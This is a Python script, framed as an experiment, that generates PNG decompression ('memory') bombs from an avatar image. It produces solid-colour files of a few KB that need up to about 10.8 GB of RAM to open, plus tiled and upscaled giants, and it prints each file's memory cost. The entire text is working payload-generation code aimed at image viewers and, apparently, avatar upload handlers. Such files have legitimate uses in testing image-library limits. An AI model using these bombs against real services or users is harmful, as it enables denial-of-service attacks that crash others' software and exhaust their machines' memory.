#!/usr/bin/env python3
"""
PNG memory bomb experiment.
Takes avatar.png and creates variants:
  1. Tiled giant PNG  - tiles avatar across huge canvas
  2. Solid color bomb - tiny file, massive RAM on open
  3. Upscaled         - nearest-neighbor to huge resolution

WARNING: opening these in image viewers will consume massive RAM.
"""
import sys
import os
from PIL import Image

avatar = Image.open("avatar.png").convert("RGB")
aw, ah = avatar.size
print(f"Source: avatar.png {aw}x{ah} {os.path.getsize('avatar.png')//1024} KB")

# --- 1. Solid color PNG bomb ---
# Single color = zlib compresses to near-zero, but RAM = W*H*3 bytes
def solid_bomb(width, height, output):
    img = Image.new("RGB", (width, height), color=(30, 30, 50))
    img.save(output, "PNG", compress_level=9)
    fsize = os.path.getsize(output)
    ram = width * height * 3
    print(f"\n[Solid bomb] {output}")
    print(f"  Resolution : {width}x{height}")
    print(f"  File size  : {fsize/1024:.1f} KB")
    print(f"  RAM on open: ~{ram/1024/1024/1024:.2f} GB")

# --- 2. Tiled avatar ---
def tiled(tile_x, tile_y, output):
    width  = aw * tile_x
    height = ah * tile_y
    canvas = Image.new("RGB", (width, height))
    for row in range(tile_y):
        for col in range(tile_x):
            canvas.paste(avatar, (col * aw, row * ah))
    canvas.save(output, "PNG", compress_level=6)
    fsize = os.path.getsize(output)
    ram = width * height * 3
    print(f"\n[Tiled] {output}")
    print(f"  Resolution : {width}x{height} ({tile_x}x{tile_y} tiles)")
    print(f"  File size  : {fsize/1024/1024:.1f} MB")
    print(f"  RAM on open: ~{ram/1024/1024:.0f} MB")

# --- 3. Nearest-neighbor upscale ---
def upscale(factor, output):
    width  = aw * factor
    height = ah * factor
    img = avatar.resize((width, height), Image.NEAREST)
    img.save(output, "PNG", compress_level=6)
    fsize = os.path.getsize(output)
    ram = width * height * 3
    print(f"\n[Upscaled x{factor}] {output}")
    print(f"  Resolution : {width}x{height}")
    print(f"  File size  : {fsize/1024/1024:.1f} MB")
    print(f"  RAM on open: ~{ram/1024/1024:.0f} MB")

# Solid bombs - tiny files, huge RAM
solid_bomb(10000,  10000,  "bomb_300mb.png")    # ~300 MB RAM
solid_bomb(30000,  30000,  "bomb_2_7gb.png")    # ~2.7 GB RAM
solid_bomb(60000,  60000,  "bomb_10gb.png")     # ~10.8 GB RAM

# Tiled avatar
tiled(10, 10, "avatar_tiled_100x.png")          # 6400x6400
tiled(30, 30, "avatar_tiled_900x.png")          # 19200x19200

# Upscaled
upscale(10, "avatar_upscaled_10x.png")          # 6400x6400
upscale(30, "avatar_upscaled_30x.png")          # 19200x19200

print("\n--- Summary ---")
print("bomb_10gb.png  : tiny file (~few KB), needs ~10 GB RAM to open")
print("avatar_tiled   : real image data, moderate file size")
print("avatar_upscaled: pixelated giant, moderate file size")
